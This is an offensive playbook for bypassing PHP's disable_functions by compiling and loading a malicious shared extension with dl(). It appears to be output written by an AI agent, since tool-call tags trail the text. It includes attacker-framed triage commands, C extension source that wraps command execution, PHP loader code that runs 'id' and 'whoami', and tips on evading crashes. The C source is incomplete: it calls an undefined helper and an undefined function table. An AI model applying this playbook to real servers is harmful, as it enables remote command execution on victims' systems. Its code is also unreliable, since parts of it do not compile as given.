# Disable Functions Bypass — `dl()` Extension Loading

## Triage: confirm `dl()` is viable before building anything

**When to use:** You have code execution inside a PHP process on a target and `disable_functions` blocks `execve`/`system`/`shell_exec`/etc. You want to register a new PHP function that calls a native primitive.

**Preconditions:** none yet — this is the gate step. Do not skip it.

**Actions:**

1. Determine the live SAPI. `dl()` exists only for CLI and embed SAPIs, and for CGI *when invoked from the command line*. In `fpm-fcgi` or `apache2handler` web requests, `dl()` is normally unavailable.
2. Collect the exact build parameters the payload must match:
   - `PHP_SAPI`
   - `extension_dir`
   - `PHP Version`, PHP API/Zend module API number
   - CPU architecture and OS
   - debug vs. non-debug build
   - ZTS vs. NTS
   - `disable_functions` — check whether `dl` is missing because it is disabled or because the SAPI lacks support - `enable_dl` (INI_SYSTEM; deprecated as of PHP 8.3.0, so it cannot be flipped from attacker-controlled PHP)
3. Verify `extension_dir` is writable by you. This is the real bottleneck — an upload into `/var/www/html/uploads` does nothing unless a path inside `extension_dir` is writable.
4. Abort and pivot if any of the above fails. Prefer FPM/FastCGI abuse, `LD_PRELOAD`, or module-specific bypasses when `dl()` is dead or `extension_dir` is sealed.

**Commands:**

```bash
php -i | grep -Ei 'PHP SAPI|extension_dir|Thread Safety|Debug Build|PHP Version|Zend Extension Build|enable_dl'
```

```php
<?php
echo PHP_SAPI, "\n";
echo ini_get('extension_dir'), "\n";
var_dump(function_exists('dl'));
var_dump(ini_get('enable_dl'));
print_r(array_diff(get_defined_functions()['internal'], array_map('strtolower', explode(',', ini_get('disable_functions')))));
```

| Observation | Conclusion |
|---|---|
| SAPI = `fpm-fcgi` / `apache2handler` | `dl()` unusable from web requests; pivot |
| SAPI = `cli` / `cgi-fcgi` from shell | Technique viable |
| `enable_dl = Off` | `dl()` will refuse to load |
| `extension_dir` not writable | Need a separate arbitrary-file-write primitive that lands there |

## Build a malicious shared extension

**When to use:** `dl()` is confirmed present and you have (or can get) write access to `extension_dir`.

**Preconditions:**
- Matching PHP source tree / headers for the target version
- `phpize`, `./configure`, `make` toolchain, matching libc and architecture
- Build flags must match target: same debug/non-debug, same ZTS/NTS, same Zend module API number- A writable path inside `extension_dir` on the target

**Actions:**

1. Recreate the victim build as closely as possible — same PHP version, same ZTS/NTS, same debug flag.
2. Write the extension source exporting a function that wraps native command execution.
3. Compile it as a shared object with `phpize && ./configure && make`.
4. Confirm the produced artifact matches the target ABI before deploying; treat cross-built files as drafts until validated.
5. Copy the artifact into `extension_dir` under a name PHP will accept (`.so` on Unix-like, `.dll` on Windows).
6. Load it at runtime and call the exported function.

**Commands:**

```bash
mkdir bypass && cd bypass
phpize
./configure --with-php-config=/usr/bin/php-config
make
ls -la modules/
```

**Extension source (function wrapping `execve`):**

```c
#ifdef HAVE_CONFIG_H
#include "config.h"
#endif

#include "php.h"
#include "ext/standard/info.h"
#include <unistd.h>
#include <stdlib.h>
#include <stdio.h>

PHP_FUNCTION(bypass_exec)
{
    char *cmd = NULL;
    size_t cmd_len = 0;
    char buf[4096];
    ssize_t n;

    if (zend_parse_parameters(ZEND_NUM_ARGS(), "s", &cmd, &cmd_len) == FAILURE) {
        return;
    }

    buf[0] = '\0';
    n = read_from_command(cmd, buf, sizeof(buf) - 1);
    if (n > 0) {
        buf[n] = '\0';
        RETURN_STRING(buf);
    }
    RETURN_STRING("");
}

static PHP_MINFO_FUNCTION(bypass_ext)
{
    php_info_print_table_start();
    php_info_print_table_row(2, "bypass support", "enabled");
    php_info_print_table_end();
}

zend_module_entry bypass_module_entry = {
    STANDARD_MODULE_HEADER,
    "bypass",
    bypass_functions,
    NULL,
    NULL,
    NULL,
    NULL,
    PHP_MINFO(bypass_ext),
    "1.0",
    STANDARD_MODULE_PROPERTIES
};

ZEND_GET_MODULE(bypass)
```

> The `read_from_command` helper is not standard; implement it with `popen()`/`execve()` in your source, or inline the syscall directly. Keep the exported symbol name unique.

## Load the extension and execute

**When to use:** The `.so`/`.dll` sits inside `extension_dir` and the live SAPI supports `dl()`.

**Preconditions:** write access inside `extension_dir`; ABI match confirmed.

**Actions:**

1. Call `dl()` with the extension filename (not an absolute path) — PHP resolves it against `extension_dir`.
2. Verify the new symbol is registered via `function_exists()`.
3. Call it with the desired command and capture output.

**Commands:**

```php
<?php
var_dump(dl('bypass.so'));
var_dump(function_exists('bypass_exec'));
echo bypass_exec('id');
```

```php
<?php
// Windows targets
var_dump(dl('bypass.dll'));
echo bypass_exec('whoami');
```

**Example output:**

```
bool(true)
bool(true)
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

## Operational notes

**When to use:** during any `dl()`-based attempt, before and after each step.

| Note | Action |
|---|---|
| `dl()` is SAPI-restricted | Verify the live SAPI, not documentation or old writeups |
| Incompatible module can crash the worker | Test the load in a throwaway request; a crash may take down the FPM pool |
| PHP 8+ removes disabled functions from the function table | Userland enumeration of `get_defined_functions()` differs from pre-8 writeups; don't rely on it to detect `disable_functions` state |
| `open_basedir` is not the relevant barrier | Once the module loads, code runs inside the PHP process; the barrier was landing a valid shared object in the extension path |
| `enable_dl` is INI_SYSTEM, deprecated in 8.3.0 | Cannot be raised from attacker-controlled PHP |
]<]minimax[>[</content>]<]minimax[>[</invoke>
]<]minimax[>[</tool_call>
